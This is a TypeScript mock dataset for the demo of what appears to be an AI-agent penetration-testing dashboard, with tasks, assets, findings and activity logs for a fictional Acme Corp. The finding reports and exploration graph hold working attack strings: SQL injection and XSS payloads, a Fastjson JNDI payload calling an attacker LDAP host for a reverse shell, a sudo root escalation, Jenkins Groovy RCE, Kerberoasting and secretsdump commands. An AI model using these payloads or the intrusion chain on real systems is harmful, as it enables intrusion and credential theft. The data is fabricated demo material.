// Rich mock dataset for the demo (NEXT_PUBLIC_MOCK=1). Shapes track lib/api.ts + lib/types.ts.
import type {
  Activity, Agent, AgentDetail, Asset, Audit, Company, Conversation, ConvTokenSummary,
  DailyTokenBucket, Edge, Finding, FindingAsset, InterceptApprovalRow, InterceptAudit,
  InterceptPending, InterceptRule, LLMPoolStatus, LLMProfile, LLMTask, MCPServer, MCPTool,
  MissingSkill, PromptVar, PromptVersion, SessionTokenUsage, Settings, SkillCall, SkillItem,
  Stats, Task, TaskCategory, TaskNode, TaskTemplate, TokenTotal, TokenUsage, Tool,
  TrafficDetail, TrafficHost, TrafficResp,
} from "@/lib/types";

const P = (o: Record<string, string>) => JSON.stringify(o);
const tok = (i: number, o: number, cr: number, cw: number): TokenTotal => ({ input_tokens: i, output_tokens: o, cache_read_tokens: cr, cache_write_tokens: cw });
const unix = (iso: string) => Math.floor(Date.parse(iso) / 1000);

// ── Tasks ──────────────────────────────────────────────────────────────────
export const ACTIVE_TASK = "t-acme-web";

type TaskSeed = [string, string, number, string, string, string, Task["status"], string, string, boolean, boolean, number, number, number, Task["engine_mode"], number[], string[], TokenTotal, Task["findings"]?, string?];
const mkTask = ([id, name, category_id, category_name, description, goal, status, created_at, last_activity, paused, active, in_flight, goals_total, goals_met, engine_mode, llm_profile_ids, source_task_ids, tokens, findings, completed_at]: TaskSeed): Task => ({
  id, name, category_id, category_name, description, goal, status, created_at, created_unix: unix(created_at),
  last_activity, last_activity_unix: unix(last_activity), paused, active, in_flight, stalled: false,
  goals_total, goals_met, engine_mode, llm_profile_id: llm_profile_ids[0], llm_profile_ids,
  active_llm_profile_id: llm_profile_ids[0], llm_failover_state: "ready", source_task_ids, tokens,
  ...(findings ? { findings } : {}),
  ...(completed_at ? { completed_at, completed_unix: unix(completed_at) } : {}),
});

export const tasks: Task[] = ([
  ["t-acme-web", "Acme external web & admin", 1, "External assessment", "External penetration of the Acme official site and admin (acme.com)", "Gain admin access to acme.com and confirm user sensitive data can be read.", "running", "2026-11-12T09:12:00Z", "2026-11-14T03:58:22Z", false, true, 3, 5, 2, "exploring", [1, 2], [], tok(1284500, 96320, 890400, 132000), { critical: 1, high: 2, medium: 1, low: 0 }],
  ["t-acme-api", "Acme API authz & injection", 2, "API focus", "Authorization bypass and injection testing on api.acme.com", "Assess authorization bypass (IDOR) and injection risks on the api.acme.com order/user APIs.", "running", "2026-11-13T14:05:00Z", "2026-11-14T03:40:10Z", false, false, 2, 4, 1, "exploring", [1, 2], ["t-acme-web"], tok(642300, 51200, 401000, 60000), { critical: 0, high: 1, medium: 1, low: 0 }],
  ["t-shop-pay", "Shop payment flows", 2, "API focus", "shop.acme.com payment and order flows", "Assess authorization bypass, amount tampering and race condition risks on the payment and order APIs.", "paused", "2026-11-10T08:30:00Z", "2026-11-11T18:40:10Z", true, false, 0, 4, 1, "paused", [2, 1], ["t-acme-web", "t-acme-api"], tok(233000, 18700, 120000, 22000)],
  ["t-vpn-edge", "Perimeter recon", 1, "External assessment", "External attack surface reconnaissance (VPN / perimeter services)", "Identify exploitable perimeter services exposed by acme.com.", "done", "2026-11-06T08:00:00Z", "2026-11-08T22:11:00Z", false, false, 0, 3, 3, "idle", [1], [], tok(512000, 40100, 300000, 41000), undefined, "2026-11-08T22:11:00Z"],
] as TaskSeed[]).map(mkTask);

export const taskCategories: TaskCategory[] = [
  { id: 1, name: "External assessment", task_count: 2, created_at: "2026-11-06T08:00:00Z", updated_at: "2026-11-13T08:00:00Z" },
  { id: 2, name: "API focus", task_count: 2, created_at: "2026-11-07T08:00:00Z", updated_at: "2026-11-12T08:00:00Z" },
];

export const taskTemplates: TaskTemplate[] = [
  { id: 1, name: "External web penetration", description: "Black-box penetration testing of the target's internet-facing exposure, covering sites, APIs and common admin entry points.", goal: "Identify and verify security issues that could lead to unauthorized access, sensitive data exposure or server compromise.", created_at: "2026-11-08T08:00:00Z", updated_at: "2026-11-13T08:00:00Z" },
  { id: 2, name: "API authorization bypass focus", description: "Focused testing of the target API's authentication, object-level authorization and role boundaries.", goal: "Confirm whether IDOR, horizontal and vertical privilege escalation, and bulk data access risks exist.", created_at: "2026-11-07T08:00:00Z", updated_at: "2026-11-12T08:00:00Z" },
];

export const getTask = (id: string) => tasks.find((t) => t.id === id);

const grandTotal: TokenTotal = tasks.reduce(
  (a, t) => tok(a.input_tokens + (t.tokens?.input_tokens ?? 0), a.output_tokens + (t.tokens?.output_tokens ?? 0), a.cache_read_tokens + (t.tokens?.cache_read_tokens ?? 0), a.cache_write_tokens + (t.tokens?.cache_write_tokens ?? 0)),
  tok(0, 0, 0, 0),
);

export function stats(taskId?: string, state: { tasks?: readonly Task[]; findings?: readonly Finding[]; activeTask?: string } = {}): Stats {
  const taskList = state.tasks ?? tasks;
  const base: Stats = { assets: assets.length, engine_mode: "exploring", llm_configured: true };
  const t = taskList.find((item) => item.id === (taskId ?? state.activeTask ?? ACTIVE_TASK));
  if (!t) return base;
  return {
    ...base,
    engine_mode: t.engine_mode ?? "idle",
    active_task: { id: t.id, in_flight: t.in_flight, goals_total: t.goals_total, goals_met: t.goals_met, engine_mode: t.engine_mode, paused: t.paused },
  };
}

// ── Companies & Assets ───────────────────────────────────────────────────────
export const companies: Company[] = [{
  id: 1, name: "Acme Corp", logo: "", asset_count: 18,
  scope: [
    { id: 1, company_id: 1, kind: "domain", domain: "acme.com", raw: "acme.com", reason: "primary domain" },
    { id: 2, company_id: 1, kind: "cidr", net: "203.0.113.0/24", raw: "203.0.113.0/24" },
    { id: 3, company_id: 1, kind: "ip", net: "198.51.100.20", raw: "198.51.100.20" },
  ],
}];

const mkAsset = (id: number, type: Asset["type"], task_ids: number[], last_seen: string, extra: Partial<Asset>): Asset => ({ id, type, company_id: 1, task_ids, last_seen, ...extra });
const mkPorts = (...pairs: [number, string][]) => pairs.map(([port, service]) => ({ port, service }));

export const assets: Asset[] = [
  mkAsset(1, "root_domain", [1], "2026-11-14T02:00:00Z", { domain: "acme.com", root_domain: "acme.com", icp: "Beijing ICP filing 2021xxxx", record_type: "A", record_value: ["203.0.113.10"] }),
  mkAsset(2, "subdomain", [1], "2026-11-14T02:01:00Z", { domain: "www.acme.com", root_domain: "acme.com", record_type: "CNAME", record_value: "acme.com" }),
  mkAsset(3, "subdomain", [2], "2026-11-14T02:02:00Z", { domain: "api.acme.com", root_domain: "acme.com", record_type: "A", record_value: ["203.0.113.11"] }),
  mkAsset(4, "subdomain", [3], "2026-11-14T02:03:00Z", { domain: "shop.acme.com", root_domain: "acme.com", record_type: "A", record_value: ["203.0.113.12"] }),
  mkAsset(5, "subdomain", [4], "2026-11-08T02:00:00Z", { domain: "vpn.acme.com", root_domain: "acme.com", record_type: "A", record_value: ["198.51.100.20"] }),
  mkAsset(6, "subdomain", [1], "2026-11-14T02:04:00Z", { domain: "admin.acme.com", root_domain: "acme.com", record_type: "A", record_value: ["203.0.113.10"] }),
  mkAsset(7, "ip", [1, 2], "2026-11-14T02:05:00Z", { ip: "203.0.113.10", c_segment: "203.0.113.0", open_ports: mkPorts([80, "http"], [443, "https"], [22, "ssh"]) }),
  mkAsset(8, "ip", [2], "2026-11-14T02:06:00Z", { ip: "203.0.113.11", c_segment: "203.0.113.0", open_ports: mkPorts([443, "https"]) }),
  mkAsset(9, "ip", [4], "2026-11-08T02:00:00Z", { ip: "198.51.100.20", c_segment: "198.51.100.0", open_ports: mkPorts([443, "https"], [500, " isakmp"]) }),
  mkAsset(10, "service", [1], "2026-11-14T02:07:00Z", { ip: "203.0.113.10", port: 443, service_type: "https", service_name: "nginx/1.24.0" }),
  mkAsset(11, "service", [4], "2026-11-08T02:00:00Z", { ip: "198.51.100.20", port: 22, service_type: "ssh", service_name: "OpenSSH 8.9p1" }),
  mkAsset(12, "app", [1], "2026-11-14T02:08:00Z", { url: "https://www.acme.com", app_name: "Acme official site", category: "corp", status_code: 200, content_length: 48213, page_title: "Acme Corp — Official Website", technologies: ["Nginx", "React", "Cloudflare"], favicon_mmh3: "-1580860059" }),
  mkAsset(13, "app", [1], "2026-11-14T02:09:00Z", { url: "https://admin.acme.com", app_name: "Admin console", category: "admin", status_code: 200, content_length: 12044, page_title: "Acme Admin Login", technologies: ["Nginx", "Vue", "Element-UI"] }),
  mkAsset(14, "app", [2], "2026-11-14T02:10:00Z", { url: "https://api.acme.com", app_name: "REST API", category: "api", status_code: 401, content_length: 45, page_title: "", technologies: ["Kong", "Node.js"] }),
  mkAsset(15, "endpoint", [2], "2026-11-14T02:11:00Z", { url: "https://api.acme.com/v1/orders", method: "GET", status_code: 200, params: [{ name: "id", in: "query" }, { name: "page", in: "query" }] }),
  mkAsset(16, "endpoint", [2], "2026-11-14T02:12:00Z", { url: "https://api.acme.com/v1/users/me", method: "GET", status_code: 200 }),
  mkAsset(17, "endpoint", [1], "2026-11-14T02:13:00Z", { url: "https://admin.acme.com/login", method: "POST", status_code: 200, params: [{ name: "username" }, { name: "password" }] }),
  mkAsset(18, "endpoint", [1], "2026-11-14T02:14:00Z", { url: "https://www.acme.com/search", method: "GET", status_code: 200, params: [{ name: "q", in: "query" }] }),
  mkAsset(19, "ip", [1], "2026-11-13T15:40:00Z", { ip: "10.0.20.15", c_segment: "10.0.20.0", open_ports: mkPorts([80, "http"], [22, "ssh"]) }),
  mkAsset(20, "ip", [1], "2026-11-13T21:00:00Z", { ip: "10.10.10.10", c_segment: "10.10.10.0", open_ports: mkPorts([88, "kerberos"], [389, "ldap"], [445, "smb"]) }),
  mkAsset(21, "ip", [1], "2026-11-13T21:00:00Z", { ip: "10.10.10.5", c_segment: "10.10.10.0", open_ports: mkPorts([445, "smb"]) }),
  mkAsset(22, "ip", [1], "2026-11-13T21:00:00Z", { ip: "10.10.10.20", c_segment: "10.10.10.0", open_ports: mkPorts([8080, "http-proxy"]) }),
  mkAsset(23, "service", [1], "2026-11-13T21:35:00Z", { ip: "10.10.10.20", port: 8080, service_type: "http", service_name: "Jenkins 2.289" }),
  mkAsset(24, "service", [1], "2026-11-13T23:55:00Z", { ip: "10.10.10.10", port: 445, service_type: "smb", service_name: "Windows Server 2019 DC" }),
  mkAsset(25, "app", [1], "2026-11-13T21:35:00Z", { url: "http://10.10.10.20:8080", app_name: "Jenkins (internal)", category: "ci", status_code: 200, content_length: 14200, page_title: "Jenkins Dashboard", technologies: ["Jenkins", "Java"] }),
  mkAsset(26, "endpoint", [1], "2026-11-13T21:35:00Z", { url: "http://10.10.10.20:8080/script", method: "GET", status_code: 200 }),
];

export const assetCounts: Record<string, number> = assets.reduce<Record<string, number>>((m, a) => { m[a.type] = (m[a.type] ?? 0) + 1; return m; }, {});

function assetRef(id: number): FindingAsset {
  const a = assets.find((c) => c.id === id);
  if (!a) throw new Error(`mock assetRef: unknown asset ${id}`);
  return { id: String(id), type: a.type, label: a.url || a.domain || a.ip || a.app_name || String(id) };
}

// ── Findings ─────────────────────────────────────────────────────────────────
const TASK_DESC: Record<string, string> = {
  "t-acme-web": "External penetration of the Acme official site and admin",
  "t-acme-api": "Authorization bypass and injection testing on api.acme.com",
  "t-shop-pay": "shop.acme.com payment and order flows",
};
const REPORTS: Record<string, string> = {
  "f-1": '## Vulnerability Overview\n\n`www.acme.com/search` has **error-based SQL injection** (MSSQL) in the `q` parameter, allowing reads of the database version, schema and even sensitive data.\n\n## Impact\n\n- The table structure and user/order data of the `acme_prod` database can be read\n- Error echo makes it quick to build exploits; high risk\n\n## Reproduction Steps\n\n1. Trigger the error-based injection:\n\n```\nGET /search?q=1\' AND 1=CONVERT(int,@@version)--\n```\n\n2. The response echoes the MSSQL version error, confirming injectability\n3. Enumerate databases further: `sqlmap -u "https://www.acme.com/search?q=1" --dbs`\n\n## Remediation\n\n- Switch everything to parameterized queries / prepared statements and eliminate string concatenation\n- Disable verbose error echo in production\n- Least privilege for the database account; disable dangerous extensions such as `xp_cmdshell`\n',
  "f-12": '## Vulnerability Overview\n\nThe `/api/import` endpoint of `shop.acme.com` uses **Fastjson 1.2.24** to parse user-controlled JSON without `safeMode` enabled; an attacker can designate an arbitrary class via `@type` to trigger **JNDI injection → remote command execution**.\n\n## Impact\n\n- An unauthenticated attacker can execute arbitrary commands on the DMZ web server (`www-data@dmz-web01`)\n- Combined with later privilege escalation, it becomes a foothold into the internal network\n\n## Reproduction Steps\n\n1. Build the JNDI payload:\n\n```json\n{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}\n```\n\n2. `POST /api/import`, `Content-Type: application/json`\n3. The target calls back to dnslog and a reverse shell lands\n\n## Remediation\n\n- Upgrade Fastjson to **1.2.83+** and enable `safeMode`\n- Add authentication and origin validation to `/api/import`\n- Egress restriction: forbid business servers from initiating LDAP/RMI connections\n',
  "f-17": "## Vulnerability Overview\n\nA DMZ foothold was gained via the external Fastjson RCE, then sudo privilege escalation, dual-NIC traversal and the unauthenticated Jenkins RCE yielded the domain account `svc_deploy`; the account belongs to **Domain Admins**, giving full control of the domain controller **DC01**.\n\n## Impact\n\n- Domain administrator access obtained; all hosts and accounts in the domain can be controlled\n- `secretsdump` exported the whole domain's NTLM hashes (including `krbtgt`), enabling golden tickets for long-term persistence\n- Internal target met\n\n## Reproduction Steps\n\n1. Log in as `svc_deploy` and export hashes:\n\n```\npsexec.py acme/svc_deploy@10.10.10.10\nsecretsdump.py acme/svc_deploy@10.10.10.10\n```\n\n2. Obtain SYSTEM on DC01 and export every hash in the domain\n\n## Remediation\n\n- Trim service account privileges, move them out of Domain Admins, and enforce tiering\n- Reset `krbtgt` twice in a row and rotate service account passwords to strong ones\n- Fix the DMZ→internal perimeter isolation and the RCE/privilege escalation chain above\n",
};
type FindingSeed = [string, number[] | null, string, Finding["severity"], Finding["status"], string, string, string, string, string?, string?];
const mkFinding = ([id, aids, vulnclass, severity, status, summary, evidence, task_id, ts, intent_id, name]: FindingSeed): Finding => ({
  id, vulnclass, severity, status, summary, evidence, task_id, task_description: TASK_DESC[task_id] ?? "", ts,
  ...(aids ? { assets: aids.map(assetRef) } : {}),
  ...(intent_id ? { intent_id } : {}),
  ...(name ? { name } : {}),
  ...(REPORTS[id] ? { report: REPORTS[id] } : {}),
});

export const findings: Finding[] = ([
  ["f-1", [18], "SQL Injection", "high", "pending", "Error-based SQL injection in the q parameter of www.acme.com/search", "GET /search?q=1' AND 1=CONVERT(int,@@version)-- → returns an MSSQL version error; the schema can be read.", "t-acme-web", "2026-11-14T01:20:00Z", "i-2", "Error-based SQL injection in the site search API"],
  ["f-2", [15], "IDOR", "high", "pending", "api.acme.com/v1/orders?id= can read other users' orders without authorization", "Changing id=1001 to id=1002 returns another user's order (including shipping address and phone number); no ownership check.", "t-acme-api", "2026-11-14T02:44:00Z", "i-5"],
  ["f-3", [3], "Weak JWT", "high", "pending", "API JWT uses a weak key and can be cracked offline to forge tokens", "HS256 with the key 'secret'; john cracks it in 5 seconds → any sub can be forged to bypass authorization.", "t-acme-api", "2026-11-14T03:02:00Z"],
  ["f-4", [18], "Reflected XSS", "medium", "pending", "Search page does not escape the q parameter; reflected XSS", "q=<script>alert(document.domain)</script> is echoed verbatim in the result title.", "t-acme-web", "2026-11-13T22:10:00Z"],
  ["f-5", [2], "Exposed .git", "medium", "pending", "www.acme.com exposes the .git directory; source code can be recovered", "GET /.git/HEAD → 200; git-dumper recovered the backend source with a commented database connection string.", "t-acme-web", "2026-11-13T20:30:00Z"],
  ["f-6", [17], "Default Credentials", "high", "pending", "admin.acme.com admin console uses the default credentials admin/admin123", "Login succeeded, entered the admin console, and can manage users and orders.", "t-acme-web", "2026-11-14T03:50:00Z", "i-3"],
  ["f-7", [17], "Open Redirect", "low", "pending", "The next parameter after login allows arbitrary redirects", "/login?next=https://evil.example redirects 302 to an external site after login.", "t-acme-web", "2026-11-13T19:12:00Z"],
  ["f-8", [17], "Missing Rate Limit", "medium", "pending", "Login endpoint has no rate limit and can be brute-forced", "1000 attempts/minute with no lockout and no captcha.", "t-acme-web", "2026-11-13T18:40:00Z"],
  ["f-9", [16], "Verbose Error", "low", "pending", "API 500 returns a stack trace, leaking paths and framework versions", "A triggered 500 returned a Node.js stack trace, leaking absolute paths and dependency versions.", "t-acme-api", "2026-11-13T23:05:00Z"],
  ["f-10", [4], "Outdated Component", "medium", "pending", "shop uses an outdated component with a known RCE", "Fingerprinting identified component v2.3.1, matching the CVE-2024-xxxx deserialization RCE.", "t-shop-pay", "2026-11-11T15:00:00Z"],
  ["f-11", null, "Hardcoded Credentials", "high", "pending", "Hardcoded database credentials sa/Acme@2021 in the leaked source", "git-dumper recovered www.acme.com/.git and obtained config.php containing a plaintext DB password, later confirmed to be reusable internally.", "t-acme-web", "2026-11-13T20:36:00Z", "ig"],
  ["f-12", [4], "Deserialization RCE", "critical", "confirmed", "Fastjson 1.2.24 deserialization remote command execution on shop.acme.com", "POST /api/import with a JNDI payload (@type:JdbcRowSetImpl) → calls back to dnslog and lands a reverse shell (www-data@dmz-web01).", "t-acme-web", "2026-11-13T15:40:00Z", "i7", "Fastjson deserialization remote command execution on the shop mall"],
  ["f-13", [19], "Privilege Escalation", "high", "pending", "DMZ foothold sudo NOPASSWD misconfiguration allows local privilege escalation to root", "sudo -l shows (ALL) NOPASSWD: /usr/bin/python3 → sudo python3 -c 'os.setuid(0);os.system(\"/bin/sh\")' gets root directly.", "t-acme-web", "2026-11-13T16:20:00Z", "i8"],
  ["f-14", [19, 21], "Network Segmentation", "medium", "pending", "DMZ host has dual NICs directly connected to the internal network; perimeter isolation is broken", "dmz-web01's second NIC is on 10.10.10.0/24 and can reach the domain controller/file server/Jenkins directly from the DMZ, bypassing network segmentation.", "t-acme-web", "2026-11-13T21:00:00Z", "i9"],
  ["f-15", [26], "Unauthenticated RCE", "high", "pending", "Unauthenticated Script Console remote command execution on the internal Jenkins", "GET /script executes Groovy without login: 'whoami'.execute().text → SYSTEM; also exported the domain account acme\\svc_deploy from the credentials store.", "t-acme-web", "2026-11-13T21:50:00Z", "i11"],
  ["f-16", [21], "Kerberoasting", "high", "pending", "Domain service account svc_sql is Kerberoastable with a weak password", "GetUserSPNs requested svc_sql's TGS; hashcat -m 13100 cracked Sql@2020 offline; the account is in the SQL admin group.", "t-acme-web", "2026-11-13T23:20:00Z", "i12"],
  ["f-17", [20], "Domain Compromise", "critical", "confirmed", "Domain controller DC01 taken (Domain Admin) — internal target met", "svc_deploy belongs to Domain Admins; psexec.py logged into DC01 with it to get SYSTEM, and secretsdump exported the whole domain's NTLM hashes (including krbtgt), completing control of the target.", "t-acme-web", "2026-11-14T00:20:00Z", "i13", "Full control of the internal domain controller DC01 (Domain Admin)"],
] as FindingSeed[]).map(mkFinding);

// ── Exploration graph ────────────────────────────────────────────────────────
type NodeSeed = [string, TaskNode["type"], string, number, string, string, string];
const mkNode = ([id, type, text, priority, state, origin, ts]: NodeSeed): TaskNode => ({
  id, type, payload: P(type === "goal" ? { text } : { summary: text }), priority, state, origin, ts,
});
const mkEdges = (rel: Edge["rel"], pairs: [string, string][]): Edge[] => pairs.map(([src, dst]) => ({ src, dst, rel }));

export const explorationGraph: { nodes: TaskNode[]; edges: Edge[] } = {
  nodes: ([
    ["root", "fact", "Root: acme.com external→internal in-depth penetration", 0, "origin", "system", "2026-11-12T09:12:00Z"],
    ["g1", "goal", "Gain admin access to acme.com", 9, "met", "goals", "2026-11-12T09:13:00Z"],
    ["g2", "goal", "Read user sensitive data", 8, "open", "goals", "2026-11-12T09:13:00Z"],
    ["g3", "goal", "Break through the DMZ from the outside and establish an internal foothold", 9, "met", "goals", "2026-11-13T14:10:00Z"],
    ["g4", "goal", "Move laterally internally and take the internal target domain controller DC01", 10, "met", "goals", "2026-11-13T20:00:00Z"],
    ["i1", "intent", "acme.com subdomain enumeration and port scanning", 6, "done", "planner", "2026-11-12T09:20:00Z"],
    ["i2", "intent", "Admin console default / weak credential testing", 9, "done", "planner", "2026-11-14T03:30:00Z"],
    ["i3", "intent", "Enumerate admin console features and user data APIs", 8, "running", "planner", "2026-11-14T03:55:00Z"],
    ["i4", "intent", "SQL injection probing on the www.acme.com/search page", 8, "done", "planner", "2026-11-13T22:00:00Z"],
    ["i5", "intent", "Authorization bypass (IDOR) testing on the api.acme.com order API", 8, "running", "planner", "2026-11-14T02:30:00Z"],
    ["ig", "intent", "www.acme.com .git source leak and hardcoded credential extraction", 7, "done", "planner", "2026-11-13T20:20:00Z"],
    ["i6", "intent", "shop.acme.com component fingerprinting and CVE correlation", 7, "done", "planner", "2026-11-13T14:20:00Z"],
    ["i7", "intent", "Trigger the shop deserialization RCE and obtain a reverse shell", 9, "done", "planner", "2026-11-13T15:10:00Z"],
    ["i8", "intent", "Local information gathering on the DMZ foothold and escalation to root", 8, "done", "planner", "2026-11-13T16:00:00Z"],
    ["i9", "intent", "Internal host discovery using the foothold as a pivot", 8, "done", "planner", "2026-11-13T20:30:00Z"],
    ["i10", "intent", "Internal credential reuse and password spraying", 8, "running", "planner", "2026-11-14T03:40:00Z"],
    ["i11", "intent", "Unauthenticated Groovy script execution (RCE) on the internal Jenkins", 9, "done", "planner", "2026-11-13T21:30:00Z"],
    ["i12", "intent", "Kerberoast domain service accounts and crack them offline", 8, "done", "planner", "2026-11-13T22:40:00Z"],
    ["i13", "intent", "Log in with domain admin credentials and take the domain controller DC01", 10, "done", "planner", "2026-11-13T23:50:00Z"],
    ["fa1", "fact", "Discovered the subdomain admin.acme.com (Element-UI admin console)", 0, "open", "work#1", "2026-11-12T09:40:00Z"],
    ["fa2", "fact", "The q parameter on the search page is an error-based injection point (MSSQL)", 0, "open", "work#4", "2026-11-13T22:05:00Z"],
    ["faGit", "fact", ".git is downloadable; git-dumper recovered the backend source", 0, "open", "workG", "2026-11-13T20:30:00Z"],
    ["faCreds", "fact", "config.php in the source hardcodes the DB password sa / Acme@2021 (suspected shared internally)", 0, "open", "workG", "2026-11-13T20:35:00Z"],
    ["fa3", "fact", "shop fingerprint matched Fastjson 1.2.24 (known deserialization RCE)", 0, "open", "work#6", "2026-11-13T14:40:00Z"],
    ["fa4", "fact", "Reverse shell succeeded: www-data@dmz-web01(10.0.20.15), in the DMZ segment", 0, "open", "work#7", "2026-11-13T15:40:00Z"],
    ["fa5", "fact", "sudo -l: (ALL) NOPASSWD: /usr/bin/python3 → escalation to root possible", 0, "open", "work#8", "2026-11-13T16:20:00Z"],
    ["fa6", "fact", "The foothold's second NIC connects directly to 10.10.10.0/24 (crossing the DMZ boundary)", 0, "open", "work#9", "2026-11-13T20:40:00Z"],
    ["fa7", "fact", "Alive internally: 10.10.10.10 DC01 (domain controller) / 10.10.10.5 FS01 (SMB) / 10.10.10.20 JENKINS", 0, "open", "work#9", "2026-11-13T21:00:00Z"],
    ["fa8", "fact", "The JENKINS /script console is unauthenticated and executes Groovy directly", 0, "open", "work#11", "2026-11-13T21:45:00Z"],
    ["fa9", "fact", "Exported the plaintext password of domain account acme\\svc_deploy from the Jenkins credentials store", 0, "open", "work#11", "2026-11-13T22:10:00Z"],
    ["fa10", "fact", "Kerberoasted svc_sql's TGS; hashcat cracked the password Sql@2020", 0, "open", "work#12", "2026-11-13T23:20:00Z"],
    ["fi1", "finding", "Admin console default credentials admin/admin123", 0, "confirmed", "work#2", "2026-11-14T03:50:00Z"],
    ["fi2", "finding", "SQL injection (search q) can read the acme_prod database", 0, "confirmed", "work#4", "2026-11-14T01:20:00Z"],
    ["fi3", "finding", "IDOR: /v1/orders?id= can read other users' orders", 0, "confirmed", "work#5", "2026-11-14T02:44:00Z"],
    ["fiSrc", "finding", "Source leak + hardcoded database credentials (sa/Acme@2021)", 0, "confirmed", "workG", "2026-11-13T20:36:00Z"],
    ["fiRce", "finding", "shop Fastjson deserialization RCE; server command execution obtained", 0, "confirmed", "work#7", "2026-11-13T15:40:00Z"],
    ["fiPriv", "finding", "Local privilege escalation to root on the DMZ foothold (sudo NOPASSWD misconfiguration)", 0, "confirmed", "work#8", "2026-11-13T16:20:00Z"],
    ["fiJenkins", "finding", "Unauthenticated Groovy on the internal Jenkins → server RCE", 0, "confirmed", "work#11", "2026-11-13T21:50:00Z"],
    ["fiKerb", "finding", "Kerberoasting cracked the domain service account svc_sql's password", 0, "confirmed", "work#12", "2026-11-13T23:20:00Z"],
    ["fiDC", "finding", "Domain controller DC01 taken (Domain Admin) — internal target met", 0, "confirmed", "work#13", "2026-11-14T00:20:00Z"],
    ["h1", "hint", "The admin console is Element-UI; run the default credential list first", 5, "consumed", "mainagent", "2026-11-14T03:20:00Z"],
    ["h2", "hint", "Attack Jenkins first internally: unauthenticated /script gives direct Groovy RCE", 6, "consumed", "mainagent", "2026-11-13T21:20:00Z"],
    ["h3", "hint", "Spray the DB credentials from the source internally; likely shared", 6, "consumed", "mainagent", "2026-11-13T23:10:00Z"],
  ] as NodeSeed[]).map(mkNode),
  edges: [
    ...mkEdges("spawns", [["root", "g1"], ["root", "g2"], ["root", "g3"], ["root", "g4"], ["g1", "i1"], ["g1", "i2"], ["g1", "i3"], ["g2", "i4"], ["g2", "i5"], ["g2", "ig"], ["g3", "i6"], ["g3", "i7"], ["g3", "i8"], ["g4", "i9"], ["g4", "i10"], ["g4", "i11"], ["g4", "i12"], ["g4", "i13"]]),
    ...mkEdges("yields", [["i1", "fa1"], ["i4", "fa2"], ["i2", "fi1"], ["i4", "fi2"], ["i5", "fi3"], ["ig", "faGit"], ["ig", "faCreds"], ["ig", "fiSrc"], ["i6", "fa3"], ["i7", "fa4"], ["i7", "fiRce"], ["i8", "fa5"], ["i8", "fiPriv"], ["i9", "fa6"], ["i9", "fa7"], ["i11", "fa8"], ["i11", "fa9"], ["i11", "fiJenkins"], ["i12", "fa10"], ["i12", "fiKerb"], ["i13", "fiDC"]]),
    ...mkEdges("derived_from", [["fa3", "i7"], ["fa4", "i8"], ["fa4", "i9"], ["faCreds", "i10"], ["fa7", "i11"], ["fa7", "i12"], ["fa9", "i13"], ["fa10", "i13"], ["h1", "i2"], ["h2", "i11"], ["h3", "i10"]]),
    ...mkEdges("proves", [["fi1", "g1"], ["fiRce", "g3"], ["fiDC", "g4"]]),
  ],
};

export const intents: TaskNode[] = explorationGraph.nodes.filter((n) => n.type === "intent");
export const frontier: TaskNode[] = explorationGraph.nodes.filter((n) => n.type === "intent" && (n.state === "open" || n.state === "running"));

// ── Activity ─────────────────────────────────────────────────────────────────
type ActSeed = [number, string, string, Activity["kind"], string, string?, string?, string?, string?, TokenTotal?];
const mkAct = ([seq, worker, ts, kind, summary, intent_id, tool, tool_use_id, detail, tk]: ActSeed): Activity => ({
  seq, worker, ts, kind, summary,
  ...(intent_id ? { intent_id } : {}),
  ...(tool ? { tool } : {}),
  ...(tool_use_id ? { tool_use_id } : {}),
  ...(detail ? { detail } : {}),
  ...(tk ?? {}),
});

export const activity: Activity[] = ([
  // Planner rounds 0..4
  [1000, "planner", "2026-11-12T09:12:10Z", "round", "Round 0 · Goal decomposition"],
  [1001, "planner", "2026-11-12T09:12:25Z", "thinking", "graph_overview: goals g1 'Gain admin access to acme.com' and g2 'Read user sensitive data' are open; facts=0. Five initial entries: www / admin / api / shop / vpn. Run ultra-light read-only probes to calibrate initial intents."],
  [1002, "planner", "2026-11-12T09:12:40Z", "tool_use", "curl -sI https://acme.com; curl -sI https://admin.acme.com", undefined, "bash", "p0-probe", "Calibrate initial intent directions with <=3 read-only probes."],
  [1003, "planner", "2026-11-12T09:12:52Z", "tool_result", "acme.com → 302 → www; Server: nginx/1.24.0\nadmin.acme.com → 200, body matches element-ui/vue fingerprints", undefined, "bash", "p0-probe", "admin is a standalone Element-UI login page; five entries confirmed."],
  [1004, "planner", "2026-11-12T09:13:00Z", "tool_use", "add_intent × 4 (batch-dispatch the first exploration directions)", undefined, "add_intent", "p0-ai", "intents=[i1 recon, i2 admin creds, i4 search SQLi, i5 order IDOR]"],
  [1005, "planner", "2026-11-12T09:13:02Z", "tool_result", "4 intents created → ids=[i1, i2, i4, i5], linked into the frontier", undefined, "add_intent", "p0-ai", "Diverse routes dispatched in parallel."],
  [1006, "planner", "2026-11-12T09:13:05Z", "text", "Derived first 4 intents: i1 asset recon, i2 admin credentials, i4 injection, i5 API IDOR. Escalate along lineage once workers produce facts."],
  [1100, "planner", "2026-11-13T14:12:00Z", "round", "Round 1 · Attack surface escalation"],
  [1101, "planner", "2026-11-13T14:12:15Z", "thinking", "workG returned faGit (.git source) and faCreds (sa/Acme@2021); work#6 returned fa3 (shop Fastjson 1.2.24 RCE). Opens direct DMZ breakthrough route."],
  [1102, "planner", "2026-11-13T14:12:28Z", "tool_use", "node_detail(faGit) — verifying workG's source recovery artifacts", undefined, "node_detail", "p1-nd", "Verify recovered artifacts before add_intent."],
  [1103, "planner", "2026-11-13T14:12:35Z", "tool_result", "faGit evidence: config.php contains $db=['host'=>'10.10.10.5','user'=>'sa','pass'=>'Acme@2021']", undefined, "node_detail", "p1-nd", "Points to internal 10.10.10.5 (FS01)."],
  [1104, "planner", "2026-11-13T14:12:50Z", "tool_use", "add_intent × 2 (Fastjson breakthrough chain)", undefined, "add_intent", "p1-ai", "intents=[i6 Fastjson CVE correlation, i7 trigger shop RCE]"],
  [1105, "planner", "2026-11-13T14:12:52Z", "tool_result", "2 intents created → ids=[i6, i7], linked into lineage via fa3", undefined, "add_intent", "p1-ai"],
  [1106, "planner", "2026-11-13T14:13:00Z", "text", "Situation escalated: registered g3 'Break through the DMZ and establish an internal foothold', dispatching i6 and i7."],
  [1200, "planner", "2026-11-13T20:25:00Z", "round", "Round 2 · Foothold established, pivoting internal"],
